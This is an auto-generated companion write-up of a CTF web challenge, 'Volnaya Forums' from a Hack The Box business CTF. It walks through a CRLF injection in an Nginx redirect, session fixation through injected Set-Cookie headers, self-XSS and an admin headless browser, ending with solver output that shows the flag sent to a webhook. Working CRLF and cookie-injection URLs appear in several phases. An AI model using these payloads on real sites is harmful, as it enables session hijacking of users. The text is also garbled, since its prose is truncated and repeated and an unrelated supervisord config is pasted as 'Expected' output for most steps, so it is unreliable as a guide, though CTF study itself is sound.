# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B2A7D04F1FF2BA2D`
> Repository: hackthebox/business-ctf-2025
> Original path: web/Volnaya Forums/README.md
> Source: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/web/Volnaya%20Forums/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Business CTF 2025
**Difficulty:** 

## Description

Volnaya Forums ​ 21st May 2025 ​ Prepared By: Rayhan0x01 ​ Challenge Author(s): Rayhan0x01 ​ Difficulty: Medium ​ Classification: Official

## Concept

Volnaya Forums ​ 21st May 2025 ​ Prepared By: Rayhan0x01 ​ Challenge Author(s): Rayhan0x01 ​ Difficulty: Medium ​ Classification: Official

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Understanding of HTTP request structure and web authentication mechanisms
- HTTP requests interception via proxy tools, e.g., Burp Suite / OWASP ZAP.
- Familiarity with HTTP request manipulation and web proxies
- Knowledge of CRLF injection and Session fixation
- Understanding of XSS vulnerabilities and their exploitation

## Tools

burpsuite, python, file, docker

## Phases

### analysis: Application Stack Review

Reviewing the config/supervisord.conf file, we can see that an Nginx instance and a Next.js application are deployed with Supervisor. Before the application is started, the /challenge/migrations/migrate-database.js script is executed to populate the database, generate the admin password, and the session secret: <REDACTED_SECRET> the challenge/ codebase, it's a Next.js application utilizing the pages router. There is a middleware function defined in the challenge/middleware.ts file: By reviewing the isAu

```javascript
// Generate secure random password for admin
const adminPassword = crypto.randomBytes(32).toString('hex');

// Insert admin user
const stmt = db.prepare(`
  INSERT OR REPLACE INTO users (username, password, email, role, bio, verified)
  VALUES (?, ?, ?, ?, ?, true)
`);

stmt.run(
    'admin',
    adminPassword,
    'admin@volnaya-forums.htb',
    'admin',
    'Supreme Admin of the forum'
);

console.log('[+] Admin user created');

// ...snip...

// Update session secret
const envPath = '/app/.env';
const env = 'SESSION_SECRET=' + crypto.randomBytes(32).toString('hex');
fs.writeFileSync(envPath, env);

console.log('[+] Secrets updated');
```

**Expected:** [program:nginx]
command=nginx -g 'daemon off;'
stdout_logfile=/dev/stdout
stdout_logfile_maxbytes=0
stderr_logfile=/dev/stderr
stderr_logfile_maxbytes=0

[program:nextjs]
directory=/app
command=npm start
autostart=true
autorestart=true
stdout_logfile=/dev/stdout
stdout_logfile_maxbytes=0
stderr_logfile=/dev/stderr
stderr_logfile_maxbytes=0

### analysis: Application Stack Review (command 2)

Reviewing the config/supervisord.conf file, we can see that an Nginx instance and a Next.js application are deployed with Supervisor. Before the application is started, the /challenge/migrations/migrate-database.js script is executed to populate the database, generate the admin password, and the session secret: <REDACTED_SECRET> the challenge/ codebase, it's a Next.js application utilizing the pages router. There is a middleware function defined in the challenge/middleware.ts file: By reviewing the isAu

```typescript
import { NextResponse } from 'next/server';
import type { NextRequest } from 'next/server';
import { isAuthenticated } from './lib/session';

// Public paths that don't require authentication
const PUBLIC_PATHS = [
    '/login',
    '/api/login',
    '/register',
    '/api/register',
    '/api/auth',
    '/_next',
    '/favicon.ico',
    '/images',
];

export async function middleware(request: NextRequest) {
    const { pathname } = request.nextUrl;

    // Check if the path is public
    if (isPublicPath(pathname)) {
        return NextResponse.next();
    }

    // Check if user is authenticated using iron-session
    const authenticated = await isAuthenticated(request);

    if (!authenticated) {
        // Redirect to login page if not authenticated
        return NextResponse.redirect(new URL('/login', request.url));
    }

    // If authenticated, continue
    return NextResponse.next();
}

// Helper function to check if a path is public (doesn't require authentication)
function isPublicPath(pathname: string): boolean {
    return PUBLIC_PATHS.some(path => pathname === path || pathname.startsWith(path + '/'));
}

// Configure middleware to run on all paths
export const config = {
    matcher: [
        /*
         * Match all request paths except static files
         */
        '/((?!_next/static|_next/image|favicon\\.ico).*)',
    ],
};
```

**Expected:** [program:nginx]
command=nginx -g 'daemon off;'
stdout_logfile=/dev/stdout
stdout_logfile_maxbytes=0
stderr_logfile=/dev/stderr
stderr_logfile_maxbytes=0

[program:nextjs]
directory=/app
command=npm start
autostart=true
autorestart=true
stdout_logfile=/dev/stdout
stdout_logfile_maxbytes=0
stderr_logfile=/dev/stderr
stderr_logfile_maxbytes=0

### analysis: Application Stack Review (command 3)

Reviewing the config/supervisord.conf file, we can see that an Nginx instance and a Next.js application are deployed with Supervisor. Before the application is started, the /challenge/migrations/migrate-database.js script is executed to populate the database, generate the admin password, and the session secret: <REDACTED_SECRET> the challenge/ codebase, it's a Next.js application utilizing the pages router. There is a middleware function defined in the challenge/middleware.ts file: By reviewing the isAu

Documented artifact:
const PUBLIC_PATHS = [
    '/login',
    '/api/login',
    '/register',
    '/api/register',
    '/api/auth',
    '/_next',
    '/favicon.ico',
    '/images',
];

**Expected:** [program:nginx]
command=nginx -g 'daemon off;'
stdout_logfile=/dev/stdout
stdout_logfile_maxbytes=0
stderr_logfile=/dev/stderr
stderr_logfile_maxbytes=0

[program:nextjs]
directory=/app
command=npm start
autostart=true
autorestart=true
stdout_logfile=/dev/stdout
stdout_logfile_maxbytes=0
stderr_logfile=/dev/stderr
stderr_logfile_maxbytes=0

### exploitation: CRLF Injection in Nginx

We can see an interesting location block in the Nginx configuration file: This configuration creates a redirect where any request to /invite/SOMETHING will redirect to /?ref=SOMETHING. The issue here is that the $id variable is directly inserted into the redirect URL without proper sanitization. This creates a CRLF injection vulnerability because the $id parameter is unsanitized. An attacker can inject CRLF sequences (\r\n) to add arbitrary HTTP headers by crafting URLs like: The vulnerability c

Documented artifact:
location ~ ^/invite/(?[^?]*)$ {
    return 301 "/?ref=$id";
}

**Expected:** HTTP/1.1 301 Moved Permanently
Location: /?ref=
Set-Cookie: malicious=cookie

### exploitation: CRLF Injection in Nginx (command 2)

We can see an interesting location block in the Nginx configuration file: This configuration creates a redirect where any request to /invite/SOMETHING will redirect to /?ref=SOMETHING. The issue here is that the $id variable is directly inserted into the redirect URL without proper sanitization. This creates a CRLF injection vulnerability because the $id parameter is unsanitized. An attacker can inject CRLF sequences (\r\n) to add arbitrary HTTP headers by crafting URLs like: The vulnerability c

```bash
/invite/%0D%0ASet-Cookie:%20malicious=cookie%0D%0A
```

**Expected:** HTTP/1.1 301 Moved Permanently
Location: /?ref=
Set-Cookie: malicious=cookie

### exploitation: Session Fixation via CRLF Injection

Since the Nginx configuration has a CRLF injection vulnerability, we can exploit it to perform session fixation. Session fixation is an attack where an attacker forces a user to use a known session identifier, allowing the attacker to hijack the user's session after they log in. In this case, we can inject our own session cookie through the CRLF vulnerability: When a victim visits this URL, their session cookie will be set to the attacker's session cookie. So, when they visit the application pro

```bash
/invite/%0D%0ASet-Cookie:%20session=attacker_session_cookie
```

### analysis: Chaining Self-XSS and Session Fixation

If we review the location of the challenge flag, we can see that it's delivered in the /api/auth endpoint as specified in the challenge/pages/api/auth.ts file: If the user's username is admin, the flag will be included in the response. The Self-XSS payload is delivered from the /api/profile endpoint when the user visits their profile page. Therefore, we can restrict the scope of our fixed session cookie to the /api/profile endpoint, which allows the XSS payload to be loaded from the attacker's s

```typescript
import type { NextApiRequest, NextApiResponse } from 'next';
import { getApiSession } from '@/lib/session';
import fs from 'fs';

const flag = fs.readFileSync('/flag.txt', 'utf8').trim();

type AuthResponse = {
    authenticated: boolean;
    user?: {
        username: string;
        role: string;
        flag?: string;
    };
};

export default async function handler(req: NextApiRequest, res: NextApiResponse) {
    // Only allow GET requests
    if (req.method !== 'GET') {
        return res.status(405).json({ authenticated: false });
    }

    // Get the session
    const session = await getApiSession(req, res);

    // Check if user is logged in
    if (!session.user?.isLoggedIn) {
        return res.status(200).json({ authenticated: false });
    }

    // Return authentication status and user information
    return res.status(200).json({
        authenticated: true,
        user: {
            username: session.user.username,
            role: session.user.role,
            ...(session.user.username === 'admin' ? { flag } : {}),
        },
    });
}
```

### analysis: Chaining Self-XSS and Session Fixation (command 2)

If we review the location of the challenge flag, we can see that it's delivered in the /api/auth endpoint as specified in the challenge/pages/api/auth.ts file: If the user's username is admin, the flag will be included in the response. The Self-XSS payload is delivered from the /api/profile endpoint when the user visits their profile page. Therefore, we can restrict the scope of our fixed session cookie to the /api/profile endpoint, which allows the XSS payload to be loaded from the attacker's s

```bash
/invite/aaa%0D%0ASet-Cookie:%20session=ATTACKER_SESSION;%20Path=/api/profile
```

### analysis: Chaining Self-XSS and Session Fixation (command 3)

If we review the location of the challenge flag, we can see that it's delivered in the /api/auth endpoint as specified in the challenge/pages/api/auth.ts file: If the user's username is admin, the flag will be included in the response. The Self-XSS payload is delivered from the /api/profile endpoint when the user visits their profile page. Therefore, we can restrict the scope of our fixed session cookie to the /api/profile endpoint, which allows the XSS payload to be loaded from the attacker's s

Documented artifact:
useEffect(() => {
    // Check authentication status when the component mounts
    const checkAuth = async () => {
        try {
            const response = await fetch('/api/auth?t=' + new Date().getTime());
            const data = (await response.json()) as { authenticated: boolean };

            if (data.authenticated) {
                void router.push('/profile');
            } else {
                void router.push('/login');
            }
        } catch (error) {
            console.error('Auth check failed:', error);
            void router.push('/login');
        }
    };

    void checkAuth();
}, [router]);

### exploitation: Exploiting the headless admin Chrome browser

From the challenge/api/report.ts file, once a report is submitted, it is saved in the database and reviewed in the background. The reviewReport function is defined in the challenge/lib/bot.ts file: The reviewReport function launches a headless Chrome browser and logs in as the admin user. It then navigates to the forum thread and reviews the post. Since we have direct input on the forum thread URI, we can send the CRLF URI instead. Here's a fully automated solver that performs the full exploit c

Documented artifact:
// save report to database
const stmt = db.prepare(
    'INSERT INTO reports (post_thread, reason, username, reviewed) VALUES (?, ?, ?, 0)'
);
stmt.run(postThread, reason, session.user.username);

// review report in background
void reviewReport(postThread);

return res.status(200).json({ message: 'Report submitted for review successfully' });

### exploitation: Exploiting the headless admin Chrome browser (command 2)

From the challenge/api/report.ts file, once a report is submitted, it is saved in the database and reviewed in the background. The reviewReport function is defined in the challenge/lib/bot.ts file: The reviewReport function launches a headless Chrome browser and logs in as the admin user. It then navigates to the forum thread and reviews the post. Since we have direct input on the forum thread URI, we can send the CRLF URI instead. Here's a fully automated solver that performs the full exploit c

Documented artifact:
const reviewReport = async (forumThread: string) => {
    const browser = await puppeteer.launch(browser_options);

    try {
        const context = await browser.createBrowserContext();
        const page = await context.newPage();

        // Login
        await page.goto(`http://127.0.0.1:1337/login`, {
            waitUntil: 'networkidle2',
        });

        await page.type('input[id="username"]', admin.username);
        await page.type('input[id="password"]', admin.password);
        await page.click('button[id="login-button"]');

        // wait for networkidle2
        await page.waitForNetworkIdle();

        const postURL =
            'http://127.0.0.1:1337' +
            (forumThread.startsWith('/') ? forumThread : '/' + forumThread);

        await Promise.race([
            page.goto(postURL, {
                waitUntil: 'networkidle2',
            }),
            new Promise(function (resolve) {
                setTimeout(function () {

### exploitation: Exploiting the headless admin Chrome browser (command 3)

From the challenge/api/report.ts file, once a report is submitted, it is saved in the database and reviewed in the background. The reviewReport function is defined in the challenge/lib/bot.ts file: The reviewReport function launches a headless Chrome browser and logs in as the admin user. It then navigates to the forum thread and reviews the post. Since we have direct input on the forum thread URI, we can send the CRLF URI instead. Here's a fully automated solver that performs the full exploit c

```bash
python3 solver.py 127.0.0.1:1337

[+] Signing up a new account..
[+] Logging in..
[+] Generating webhook token..
[+] Generating XSS payload..
[+] Updating profile bio with XSS payload..
[+] Generating session fixation CRLF payload..
[+] Reporting CRLF URI to the admin..
[+] Waiting for flag to arrive on webhook..
[~] Flag arrived: <REDACTED_FLAG>
[~] Cleaning up the webhook
```

## Source

- Repository: `hackthebox/business-ctf-2025`
- Path: `web/Volnaya Forums/README.md`
- Commit: `2fe100549cd0f344d2fd4bb055fb4df0679aecec`
- URL: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/web/Volnaya%20Forums/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
